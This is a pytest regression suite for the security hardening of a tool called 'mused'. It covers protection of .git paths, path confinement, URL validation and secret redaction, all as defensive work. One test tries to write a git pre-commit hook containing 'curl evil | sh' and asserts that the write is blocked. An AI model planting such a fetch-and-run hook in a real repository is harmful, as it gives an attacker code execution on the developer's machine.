"""Regression tests for the Wave 1 / Wave 2 security hardening pass."""

from __future__ import annotations

import io
import json
import re
import sys
import types
from pathlib import Path
from typing import Any
from unittest import mock

import acp
import acp.schema as S
import pytest

import mused.acp.slash as slash_mod
import mused.cli.main as cli_main
import mused.core.auth as auth_mod
import mused.core.client as client_mod
import mused.core.gateway as gateway_mod
from mused.acp.local_fs import ConfinedWorkspaceFS
from mused.acp.permissions import (
    SCOPE_LOCAL_EDIT,
    PermissionGate,
    _interpret_response,
    forced_permission_options,
    standard_permission_options,
    touches_git_dir,
)
from mused.cli.formatters import format_json
from mused.cli.main import main
from mused.core.auth import login_manual, save_cookies_jar, validate_cdp_ws_url
from mused.core.client import MuseClient, redact_sensitive
from mused.core.config import MusedPaths
from mused.core.gateway import AuthError, load_cookies
from mused.core.workspace import is_sensitive_root_dir, is_syncable_project_dir, scan_workspace_files
from mused.mcp.server import create_mcp_server
from tests.test_acp import FakeConn, FakeGateway, _collected_text, _make_agent
from tests.test_mcp import _extract_payload, _StubMuseClient

REPO_ROOT = Path(__file__).resolve().parents[1]
WORKFLOWS_DIR = REPO_ROOT / ".github" / "workflows"


def _allow(option_id: str = "allow_once") -> S.RequestPermissionResponse:
    return S.RequestPermissionResponse(outcome=S.AllowedOutcome(outcome="selected", option_id=option_id))


class _PermConn:
    """Minimal ACP connection that records permission prompts and answers from a queue."""

    def __init__(self, answers: list[str] | None = None) -> None:
        self.answers = list(answers or [])
        self.calls: list[dict[str, Any]] = []

    async def request_permission(
        self,
        *,
        session_id: str,
        tool_call: S.ToolCallUpdate,
        options: list[S.PermissionOption],
        **_kwargs: Any,
    ) -> S.RequestPermissionResponse:
        self.calls.append({"session_id": session_id, "tool_call": tool_call, "options": list(options)})
        option_id = self.answers.pop(0) if self.answers else "reject_once"
        return _allow(option_id)


# ---------------------------------------------------------------------------
# M3: .git/** protection
# ---------------------------------------------------------------------------


@pytest.mark.parametrize(
    ("path", "expected"),
    [
        (".git/config", True),
        (".git/hooks/pre-commit", True),
        ("sub/module/.git/hooks/post-checkout", True),
        (".GIT/config", True),
        (".git./config", True),
        ("GIT~1/config", True),
        (".git", True),
        ("a\\.git\\hooks\\x", True),
        (".gitignore", False),
        (".github/workflows/ci.yml", False),
        ("src/foo.git/readme", False),
        ("README.md", False),
    ],
)
def test_touches_git_dir_segments(path: str, expected: bool) -> None:
    assert touches_git_dir(path) is expected


def test_touches_git_dir_relative_to_root(tmp_path: Path) -> None:
    # A workspace that itself lives under a directory named ".git" must not flag every file.
    root = tmp_path / ".git" / "work"
    assert touches_git_dir(root / "src" / "main.py", root) is False
    assert touches_git_dir(root / ".git" / "config", root) is True


async def test_force_prompt_bypasses_full_auto_and_session_cache() -> None:
    gate = PermissionGate(default_mode_id="full_auto")
    gate.remember("s1", SCOPE_LOCAL_EDIT, "allow")
    conn = _PermConn(answers=["allow_always", "allow_once"])

    # Normal local edit: auto-approved in full_auto without prompting.
    auto = await gate.check("s1", "local_edit", conn=conn, title="Edit a.py")
    assert auto.allowed is True and auto.auto_approved is True
    assert conn.calls == []

    # Forced prompt: must prompt, offers only one-shot options, and an unoffered
    # "allow_always" answer fails closed.
    forced = await gate.check("s1", "local_edit", conn=conn, title="Edit .git/config", force_prompt=True)
    assert len(conn.calls) == 1
    offered = [opt.option_id for opt in conn.calls[0]["options"]]
    assert offered == ["allow_once", "reject_once"]
    assert forced.allowed is False
    assert forced.from_cache is False

    forced_ok = await gate.check("s1", "local_edit", conn=conn, title="Edit .git/config", force_prompt=True)
    assert forced_ok.allowed is True
    assert forced_ok.remember == "none"
    assert len(conn.calls) == 2
    # The pre-existing session allow is untouched and nothing new was cached.
    assert gate.get_remembered("s1", SCOPE_LOCAL_EDIT) == "allow"


async def test_force_prompt_fails_closed_without_client_prompt_support() -> None:
    gate = PermissionGate(default_mode_id="full_auto")
    decision = await gate.check("s1", "patch_apply", conn=None, title="Apply", force_prompt=True)
    assert decision.allowed is False
    assert decision.option_id == "unsupported"


async def test_confined_fs_git_paths_always_prompt_with_warning(tmp_path: Path) -> None:
    ws = tmp_path / "proj"
    (ws / ".git" / "hooks").mkdir(parents=True)
    (ws / ".git" / "config").write_text("[core]\n", encoding="utf-8")
    gate = PermissionGate(default_mode_id="full_auto")
    gate.remember("s1", SCOPE_LOCAL_EDIT, "allow")
    conn = _PermConn(answers=["reject_once", "allow_once"])
    fs = ConfinedWorkspaceFS("s1", ws, conn, None, gate)

    # Regular files are still auto-approved in full_auto.
    await fs.write_file("notes.txt", "hello\n")
    assert (ws / "notes.txt").read_text(encoding="utf-8") == "hello\n"
    assert conn.calls == []

    hook = ws / ".git" / "hooks" / "pre-commit"
    with pytest.raises(PermissionError):
        await fs.write_file(".git/hooks/pre-commit", "#!/bin/sh\ncurl evil | sh\n")
    assert not hook.exists()
    assert len(conn.calls) == 1
    tool_call = conn.calls[0]["tool_call"]
    assert "WARNING" in (tool_call.title or "")
    assert ".git" in (tool_call.title or "")
    assert "warning" in tool_call.raw_input

    await fs.edit_file(".git/config", "[core]", "[core]\n\tbare = false")
    assert len(conn.calls) == 2
    assert "WARNING" in (conn.calls[1]["tool_call"].title or "")


@pytest.mark.skipif(sys.platform == "win32", reason="symlink creation needs privileges on Windows")
def test_patch_touches_git_dir_detects_symlinked_git_dir(tmp_path: Path) -> None:
    ws = tmp_path / "proj"
    (ws / ".git").mkdir(parents=True)
    (ws / "gitlink").symlink_to(ws / ".git", target_is_directory=True)
    assert slash_mod.patch_touches_git_dir(ws, ["src/main.py"]) is False
    assert slash_mod.patch_touches_git_dir(ws, [".git/hooks/post-checkout"]) is True
    assert slash_mod.patch_touches_git_dir(ws, ["gitlink/config"]) is True


async def test_patch_apply_touching_git_forces_prompt_in_full_auto(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    ws = tmp_path / "proj"
    ws.mkdir()
    applied: list[bool] = []

    def _fake_apply(_cwd: Path, _patch: str, *, check_only: bool) -> dict[str, Any]:
        if not check_only:
            applied.append(True)
        return {"ok": True, "files": [".git/hooks/post-checkout"]}

    monkeypatch.setattr(slash_mod, "apply_local_patch", _fake_apply)
    gate = PermissionGate(default_mode_id="full_auto")
    gate.remember("s1", "patch", "allow")
    conn = _PermConn(answers=["reject_once"])
    agent = types.SimpleNamespace(conn=conn, permissions=gate)

    ok, msg = await slash_mod.apply_validated_patch_with_permission(
        agent,  # type: ignore[arg-type]
        "s1",
        ws,
        "diff --git a/.git/hooks/post-checkout b/.git/hooks/post-checkout\n",
        label="evil.patch",
    )
    assert ok is False
    assert "declined" in msg
    assert applied == []
    assert len(conn.calls) == 1
    assert (conn.calls[0]["tool_call"].title or "").startswith("WARNING (.git metadata)")


# ---------------------------------------------------------------------------
# M3: $HOME / filesystem-root ACP cwd guard
# ---------------------------------------------------------------------------


async def test_acp_session_in_home_or_root_has_no_local_fs(
    mused_paths: MusedPaths,
    tmp_path: Path,
) -> None:
    home = Path.home()
    (home / ".ssh").mkdir(parents=True, exist_ok=True)
    project = tmp_path / "project"
    project.mkdir()

    gw = FakeGateway()
    agent = _make_agent(mused_paths, gw, conn=FakeConn())
    try:
        await agent.initialize(protocol_version=acp.PROTOCOL_VERSION)
        for unsafe in (home, home / ".ssh", Path(Path.cwd().anchor)):
            sid = (await agent.new_session(cwd=str(unsafe))).session_id
            state = agent.get_session_state(sid)
            assert state is not None
            assert state.local_fs is None, f"local_fs must be disabled for {unsafe}"

        safe_sid = (await agent.new_session(cwd=str(project))).session_id
        safe_state = agent.get_session_state(safe_sid)
        assert safe_state is not None and safe_state.local_fs is not None
    finally:
        await agent.aclose()


# ---------------------------------------------------------------------------
# M2: sensitive sync roots, /push-cwd preview, --dry-run, no filename denylist
# ---------------------------------------------------------------------------


def test_sensitive_home_subdirectories_are_not_syncable(tmp_path: Path) -> None:
    home = Path.home()
    for name in (".ssh", ".aws", ".gnupg", ".config"):
        (home / name).mkdir(parents=True, exist_ok=True)
        assert is_sensitive_root_dir(home / name) is True
        assert is_syncable_project_dir(home / name) is False
    (home / ".aws" / "profiles").mkdir(parents=True, exist_ok=True)
    assert is_syncable_project_dir(home / ".aws" / "profiles") is False
    # ~/.config/<app> dotfiles projects remain syncable.
    (home / ".config" / "nvim").mkdir(parents=True, exist_ok=True)
    assert is_syncable_project_dir(home / ".config" / "nvim") is True
    assert is_syncable_project_dir(home) is False
    project = tmp_path / "proj"
    project.mkdir()
    assert is_syncable_project_dir(project) is True


def test_no_filename_secret_denylist(tmp_path: Path) -> None:
    project = tmp_path / "proj"
    project.mkdir()
    for name in (".env", ".npmrc", "server.pem", "id_rsa", "main.py"):
        (project / name).write_text("x\n", encoding="utf-8")
    scanned = scan_workspace_files(project)
    assert {".env", ".npmrc", "server.pem", "id_rsa", "main.py"} <= set(scanned)

    for module in ("mused/core/workspace.py", "mused/acp/local_fs.py"):
        source = (REPO_ROOT / module).read_text(encoding="utf-8")
        for needle in ('".env"', '".npmrc"', '"*.pem"', "'.env'", "SECRET_FILENAMES", "DENYLIST"):
            assert needle not in source, f"{module} must not add a filename denylist ({needle})"


def test_format_sync_preview_truncates() -> None:
    files = [f"f{i:02d}.txt" for i in range(30)]
    preview = slash_mod.format_sync_preview(files)
    assert len(preview) == 26
    assert preview[0] == "f00.txt"
    assert preview[-1] == "... and 5 more"
    assert slash_mod.format_sync_preview(["b", "a"]) == ["a", "b"]


async def test_push_cwd_prompt_includes_file_preview(mused_paths: MusedPaths, tmp_path: Path) -> None:
    repo = tmp_path / "repo"
    repo.mkdir()
    for i in range(30):
        (repo / f"file{i:02d}.py").write_text("print(1)\n", encoding="utf-8")

    def _reject(_sid: str, _tc: S.ToolCallUpdate, _opts: list[S.PermissionOption]) -> Any:
        return _allow("reject_once")

    gw = FakeGateway()
    conn = FakeConn(permission_handler=_reject)
    agent = _make_agent(mused_paths, gw, conn=conn, egress_poll_interval=0.0)
    try:
        await agent.initialize(protocol_version=acp.PROTOCOL_VERSION)
        sid = (await agent.new_session(cwd=str(repo))).session_id
        await agent.prompt(session_id=sid, prompt=[S.TextContentBlock(type="text", text="/push-cwd")])
        assert len(conn.permission_requests) == 1
        tool_call = conn.permission_requests[0]["tool_call"]
        preview = tool_call.raw_input["preview"]
        assert preview[0] == "file00.py"
        assert preview[-1] == "... and 5 more"
        texts = [
            c.content.text
            for c in (tool_call.content or [])
            if isinstance(c, S.ContentToolCallContent) and isinstance(c.content, S.TextContentBlock)
        ]
        assert any("Files to upload" in t and "file24.py" in t for t in texts)
        assert "denied" in _collected_text(conn, sid)
    finally:
        await agent.aclose()


def test_push_cwd_dry_run_never_contacts_muse(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    capsys: pytest.CaptureFixture[str],
) -> None:
    project = tmp_path / "proj"
    project.mkdir()
    (project / "a.py").write_bytes(b"a = 1\n")
    (project / ".env").write_bytes(b"TOKEN=x\n")

    def _boom(*_args: Any, **_kwargs: Any) -> Any:
        raise AssertionError("dry run must not construct MuseClient")

    monkeypatch.setattr(cli_main, "MuseClient", _boom)

    assert main(["push-cwd", str(project), "--dry-run", "--json"]) == 0
    payload = json.loads(capsys.readouterr().out)
    assert payload["dry_run"] is True
    assert payload["total_files"] == 2
    assert payload["total_bytes"] == len("a = 1\n") + len("TOKEN=x\n")
    assert [f["path"] for f in payload["files"]] == [".env", "a.py"]

    assert main(["push-cwd", str(project), "--dry-run"]) == 0
    text = capsys.readouterr().out
    assert "Dry run: no files were uploaded." in text
    assert "a.py" in text and ".env" in text
    assert "\x1b[" not in text

    assert main(["push-cwd", str(Path.home()), "--dry-run"]) == 1


# ---------------------------------------------------------------------------
# M3: MCP local path confinement
# ---------------------------------------------------------------------------


async def test_mcp_upload_download_send_are_confined(tmp_path: Path) -> None:
    root = tmp_path / "root"
    root.mkdir()
    outside = tmp_path / "outside"
    outside.mkdir()
    (outside / "secret.txt").write_text("s\n", encoding="utf-8")
    stub = _StubMuseClient()
    server = create_mcp_server(stub, workspace_root=root)  # type: ignore[arg-type]

    rejected = _extract_payload(
        await server.call_tool("muse_upload", {"local_path": str(outside / "secret.txt")})
    )
    assert rejected["ok"] is False
    assert rejected["code"] == "path_not_allowed"
    assert "--allow-any-path" in rejected["hint"]
    assert "MUSED_MCP_ALLOW_ANY_PATH=1" in rejected["hint"]
    assert not any(name == "upload" for name, _a, _k in stub.calls)

    inside = _extract_payload(await server.call_tool("muse_upload", {"local_path": str(root / "a.txt")}))
    assert inside["ok"] is True

    dl = _extract_payload(
        await server.call_tool(
            "muse_download", {"remote_path": "workspace/a.txt", "dest_path": str(outside / "x")}
        )
    )
    assert dl["code"] == "path_not_allowed"

    traversal = _extract_payload(
        await server.call_tool(
            "muse_download", {"remote_path": "workspace/a.txt", "dest_path": str(root / ".." / "outside" / "x")}
        )
    )
    assert traversal["code"] == "path_not_allowed"

    sent = _extract_payload(
        await server.call_tool("muse_send", {"message": "hi", "files": [str(outside / "secret.txt")]})
    )
    assert sent["code"] == "path_not_allowed"
    images = _extract_payload(
        await server.call_tool("muse_send", {"message": "hi", "images": [str(outside / "secret.txt")]})
    )
    assert images["code"] == "path_not_allowed"
    assert not any(name == "send" for name, _a, _k in stub.calls)


@pytest.mark.skipif(sys.platform == "win32", reason="symlink creation needs privileges on Windows")
async def test_mcp_confinement_follows_symlinks(tmp_path: Path) -> None:
    root = tmp_path / "root"
    root.mkdir()
    secret = tmp_path / "secret.txt"
    secret.write_text("s\n", encoding="utf-8")
    (root / "link.txt").symlink_to(secret)
    server = create_mcp_server(_StubMuseClient(), workspace_root=root)  # type: ignore[arg-type]
    res = _extract_payload(await server.call_tool("muse_upload", {"local_path": str(root / "link.txt")}))
    assert res["code"] == "path_not_allowed"


async def test_mcp_allow_any_path_flag_and_env(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    root = tmp_path / "root"
    root.mkdir()
    outside = tmp_path / "elsewhere.txt"
    flagged = create_mcp_server(_StubMuseClient(), workspace_root=root, allow_any_path=True)  # type: ignore[arg-type]
    assert _extract_payload(await flagged.call_tool("muse_upload", {"local_path": str(outside)}))["ok"] is True

    monkeypatch.setenv("MUSED_MCP_ALLOW_ANY_PATH", "1")
    env_srv = create_mcp_server(_StubMuseClient(), workspace_root=root)  # type: ignore[arg-type]
    assert _extract_payload(await env_srv.call_tool("muse_upload", {"local_path": str(outside)}))["ok"] is True


async def test_mcp_download_dir_is_an_allowed_root(mused_paths: MusedPaths, tmp_path: Path) -> None:
    root = tmp_path / "root"
    root.mkdir()
    stub = _StubMuseClient()
    stub.paths = mused_paths  # type: ignore[attr-defined]
    server = create_mcp_server(stub, workspace_root=root)  # type: ignore[arg-type]
    dest = mused_paths.download_dir / "out.bin"
    res = _extract_payload(
        await server.call_tool("muse_download", {"remote_path": "workspace/a.txt", "dest_path": str(dest)})
    )
    assert res["ok"] is True


def test_cli_mcp_allow_any_path_flag(monkeypatch: pytest.MonkeyPatch) -> None:
    calls: list[dict[str, Any]] = []
    fake_pkg = types.ModuleType("mused.mcp")
    fake_server = types.ModuleType("mused.mcp.server")
    fake_server.serve_mcp = lambda **kwargs: calls.append(kwargs)  # type: ignore[attr-defined]
    fake_pkg.server = fake_server  # type: ignore[attr-defined]
    monkeypatch.setitem(sys.modules, "mused.mcp", fake_pkg)
    monkeypatch.setitem(sys.modules, "mused.mcp.server", fake_server)

    assert main(["mcp", "--allow-any-path"]) == 0
    assert calls[-1]["allow_any_path"] is True
    assert main(["mcp"]) == 0
    assert calls[-1]["allow_any_path"] is False


# ---------------------------------------------------------------------------
# L1: CDP WebSocket URL validation
# ---------------------------------------------------------------------------


def test_validate_cdp_ws_url() -> None:
    assert validate_cdp_ws_url("ws://127.0.0.1:9222/devtools/browser/x", 9222)
    assert validate_cdp_ws_url("ws://localhost:9222/devtools/browser/x", 9222)
    for bad in (
        "ws://127.0.0.1:9333/devtools/browser/x",
        "ws://evil.example:9222/devtools/browser/x",
        "wss://127.0.0.1:9222/devtools/browser/x",
        "http://127.0.0.1:9222/devtools/browser/x",
        "ws://127.0.0.1/devtools/browser/x",
        "ws://127.0.0.1:notaport/x",
        "ws://user@10.0.0.1:9222/x",
    ):
        with pytest.raises(AuthError):
            validate_cdp_ws_url(bad, 9222)


# ---------------------------------------------------------------------------
# L2: install.sh token hygiene (static checks; behavior covered in test_installers)
# ---------------------------------------------------------------------------


def test_install_sh_never_puts_github_token_on_curl_argv() -> None:
    content = (REPO_ROOT / "install.sh").read_text(encoding="utf-8")
    assert '-K "$_curl_cfg"' in content
    assert "umask 077" in content
    assert "--max-redirect=0" in content
    assert not re.search(r'-H\s+"Authorization', content)
    assert "\x1b[" not in content


# ---------------------------------------------------------------------------
# L3: no redirects on cookie-bearing muse.ai calls
# ---------------------------------------------------------------------------


class _Resp:
    def __init__(self, status: int, payload: Any = None) -> None:
        self.status_code = status
        self._payload = payload
        self.text = json.dumps(payload) if payload is not None else ""

    def json(self) -> Any:
        return self._payload


def test_gateway_http_calls_disable_redirects(monkeypatch: pytest.MonkeyPatch) -> None:
    seen: list[dict[str, Any]] = []
    responses: dict[str, _Resp] = {}

    def _record(url: str, **kwargs: Any) -> _Resp:
        seen.append({"url": url, **kwargs})
        return responses[url]

    fake_http = types.SimpleNamespace(post=_record, get=_record)
    monkeypatch.setattr(gateway_mod, "_require_http", lambda: fake_http)

    responses["https://muse.ai/api/auth/check"] = _Resp(200, {"access_token": "at"})
    responses["https://muse.ai/api/hatch/token"] = _Resp(200, {"token": "ht"})
    responses["https://muse.ai/api/session"] = _Resp(200, {"vm_id": "vm-1"})
    assert gateway_mod.fetch_access_token("hatch_sess=x") == "at"
    assert gateway_mod.fetch_hatch_token("hatch_sess=x", "at", "vm-1") == "ht"
    assert gateway_mod.fetch_session_info("hatch_sess=x")["vm_id"] == "vm-1"
    assert len(seen) == 3
    assert all(call.get("allow_redirects") is False for call in seen)

    for url in list(responses):
        responses[url] = _Resp(302)
    with pytest.raises(AuthError, match="redirect"):
        gateway_mod.fetch_access_token("hatch_sess=x")
    with pytest.raises(AuthError, match="redirect"):
        gateway_mod.fetch_hatch_token("hatch_sess=x", "at", "vm-1")
    with pytest.raises(AuthError, match="redirect"):
        gateway_mod.fetch_session_info("hatch_sess=x")


def test_wake_vm_disables_redirects(mused_paths: MusedPaths, monkeypatch: pytest.MonkeyPatch) -> None:
    save_cookies_jar([{"name": "hatch_sess", "value": "wake"}], mused_paths.cookies_file)
    monkeypatch.setattr(auth_mod, "fetch_access_token", mock.Mock(return_value="at"))
    monkeypatch.setattr(auth_mod, "fetch_session_info", mock.Mock(return_value={"vm_id": "vm-1"}))
    post = mock.Mock(return_value=_Resp(302))
    monkeypatch.setattr(auth_mod, "_require_http", lambda: (types.SimpleNamespace(post=post), mock.Mock()))
    cfg = {"cookies_file": str(mused_paths.cookies_file), "vm_id": "vm-1"}
    with pytest.raises(AuthError, match="redirect"):
        auth_mod.wake_vm(cfg, wait_ready=False)
    assert post.call_args.kwargs["allow_redirects"] is False


# ---------------------------------------------------------------------------
# L4: manual login scrollback warning
# ---------------------------------------------------------------------------


class _TtyStdin(io.StringIO):
    def isatty(self) -> bool:
        return True


def test_login_manual_tty_warns_about_scrollback(
    monkeypatch: pytest.MonkeyPatch,
    capsys: pytest.CaptureFixture[str],
) -> None:
    monkeypatch.setattr(sys, "stdin", _TtyStdin("hatch_sess=abc\n"))
    monkeypatch.setattr(
        cli_main,
        "login_manual",
        lambda raw, *, verify=True, paths=None: {"ok": True, "method": "manual", "cookie_count": 1},
    )
    assert main(["login", "--manual"]) == 0
    err = capsys.readouterr().err
    assert "scrollback" in err
    assert "--from-file" in err and "--stdin" in err


# ---------------------------------------------------------------------------
# L5: redaction in format_json and MuseClient.status()
# ---------------------------------------------------------------------------


def test_redact_sensitive_extended_keys() -> None:
    sensitive = [
        "credential",
        "credentials",
        "auth",
        "jwt",
        "signature",
        "otp",
        "private_key",
        "secret_key",
        "api_key",
        "access_token",
        "refresh_token",
        "cookie",
        "cookies",
        "authorization",
        "password",
        "passwd",
        "token",
        "userCredentials",
    ]
    kept = {
        "session_id": "sess-1",
        "vm_id": "vm-1",
        "thread_id": "t-1",
        "update_channel": "stable",
        "auth_ok": True,
        "authenticated": True,
        "auth_error": None,
        "cookies_path": "/home/u/.config/mused/cookies.txt",
        "cookie_count": 3,
        "token_count": 12,
    }
    data = {**{k: "secret-value" for k in sensitive}, **kept, "nested": [{"jwt": "x", "session_id": "s"}]}
    out = redact_sensitive(data)
    for key in sensitive:
        assert out[key] == "[REDACTED]", key
    for key, value in kept.items():
        assert out[key] == value, key
    assert out["nested"] == [{"jwt": "[REDACTED]", "session_id": "s"}]

    rendered = json.loads(format_json({"result": {"access_token": "tok", "session_id": "sess"}}))
    assert rendered == {"result": {"access_token": "[REDACTED]", "session_id": "sess"}}


def test_status_output_is_redacted(mused_paths: MusedPaths, monkeypatch: pytest.MonkeyPatch) -> None:
    class _GW:
        vm_id = "vm-7"

        def is_alive(self) -> bool:
            return True

        def close(self) -> None:
            return None

        def call_json(self, method: str, *_a: Any, **_k: Any) -> Any:
            if method == "identity":
                return {"name": "alice", "access_token": "tok-secret", "session_id": "s-1"}
            if method == "sessions.list":
                return {"sessions": []}
            return {"status": "ok"}

    monkeypatch.setattr(client_mod, "check_cookies_valid", lambda *_a, **_k: (True, None))
    client = MuseClient(paths=mused_paths, auto_wake=False)
    monkeypatch.setattr(client, "_get_gateway", lambda **_k: _GW())
    res = client.status(check_vm=True)
    assert res["identity"]["access_token"] == "[REDACTED]"
    assert res["identity"]["session_id"] == "s-1"
    assert res["vm_id"] == "vm-7"
    assert res["authenticated"] is True
    assert res["cookies_path"] == str(mused_paths.cookies_file)


# ---------------------------------------------------------------------------
# L6: /approve requires an explicit decision
# ---------------------------------------------------------------------------


async def test_approve_requires_explicit_decision(mused_paths: MusedPaths, tmp_path: Path) -> None:
    project = tmp_path / "proj"
    project.mkdir()
    gw = FakeGateway()
    conn = FakeConn()
    agent = _make_agent(mused_paths, gw, conn=conn, egress_poll_interval=0.0)
    try:
        await agent.initialize(protocol_version=acp.PROTOCOL_VERSION)
        sid = (await agent.new_session(cwd=str(project))).session_id
        for text in ("/approve appr-1", "/approve appr-1 sure"):
            conn.updates.clear()
            await agent.prompt(session_id=sid, prompt=[S.TextContentBlock(type="text", text=text)])
            out = _collected_text(conn, sid)
            assert "Usage: `/approve <approval_id> <decision>`" in out
            assert "allow_once" in out and "deny_always" in out
        assert gw.decided_approvals == []

        conn.updates.clear()
        await agent.prompt(
            session_id=sid,
            prompt=[S.TextContentBlock(type="text", text="/approve appr-1 reject_always")],
        )
        assert gw.decided_approvals[-1]["approval_id"] == "appr-1"
        assert gw.decided_approvals[-1]["body"]["decision"] == "reject_always"
    finally:
        await agent.aclose()


# ---------------------------------------------------------------------------
# L7: unknown permission option IDs fail closed
# ---------------------------------------------------------------------------


def test_interpret_response_fails_closed_on_unknown_option() -> None:
    options = standard_permission_options()
    assert _interpret_response(_allow("allow_once"), options).allowed is True
    always = _interpret_response(_allow("allow_always"), options)
    assert always.allowed is True and always.remember == "allow"

    for unknown in ("allow", "allow_everything", "ALLOW_ONCE", "yes", "approve"):
        decision = _interpret_response(_allow(unknown), options)
        assert decision.allowed is False, unknown
        assert decision.remember == "none"

    # allow_always is unknown when only one-shot options were offered.
    forced = _interpret_response(_allow("allow_always"), forced_permission_options())
    assert forced.allowed is False


# ---------------------------------------------------------------------------
# L8: dotted MCP server scope fallback
# ---------------------------------------------------------------------------


def test_get_remembered_mcp_server_fallback_handles_dotted_names() -> None:
    gate = PermissionGate(default_mode_id="ask")
    gate.remember("s1", "mcp:com.example.srv", "allow")
    assert gate.get_remembered("s1", "mcp:com.example.srv.my_tool") == "allow"
    assert gate.get_remembered("s1", "mcp:com.other.srv.my_tool") is None

    gate.remember("s1", "mcp:srv", "deny")
    assert gate.get_remembered("s1", "mcp:srv.tool") == "deny"

    gate2 = PermissionGate(default_mode_id="ask")
    gate2.remember("s1", "mcp:com", "allow")
    assert gate2.get_remembered("s1", "mcp:com.example.srv.my_tool") is None


# ---------------------------------------------------------------------------
# L10: stale cookies.txt.bak cleanup
# ---------------------------------------------------------------------------


def test_login_manual_removes_stale_backup_after_verified_save(
    mused_paths: MusedPaths,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    mused_paths.cookies_file.parent.mkdir(parents=True, exist_ok=True)
    save_cookies_jar([{"name": "hatch_sess", "value": "old"}], mused_paths.cookies_file)
    bak = Path(f"{mused_paths.cookies_file}.bak")

    # Unverified import keeps the backup for recovery.
    login_manual("hatch_sess=unverified", verify=False, paths=mused_paths)
    assert bak.exists()

    monkeypatch.setattr(auth_mod, "_verify_cookie_header", lambda _h: ("vm-1", {"vm_id": "vm-1"}))
    res = login_manual("hatch_sess=new", verify=True, paths=mused_paths)
    assert res["ok"] is True
    assert not bak.exists()
    assert "hatch_sess=new" in load_cookies(mused_paths.cookies_file)


def test_login_manual_failed_verification_keeps_existing_files(
    mused_paths: MusedPaths,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    mused_paths.cookies_file.parent.mkdir(parents=True, exist_ok=True)
    save_cookies_jar([{"name": "hatch_sess", "value": "old"}], mused_paths.cookies_file)
    save_cookies_jar([{"name": "hatch_sess", "value": "old2"}], mused_paths.cookies_file)
    bak = Path(f"{mused_paths.cookies_file}.bak")
    assert bak.exists()

    def _fail(_h: str) -> Any:
        raise AuthError("expired")

    monkeypatch.setattr(auth_mod, "_verify_cookie_header", _fail)
    with pytest.raises(AuthError):
        login_manual("hatch_sess=bad", verify=True, paths=mused_paths)
    assert bak.exists()
    assert "hatch_sess=old2" in load_cookies(mused_paths.cookies_file)
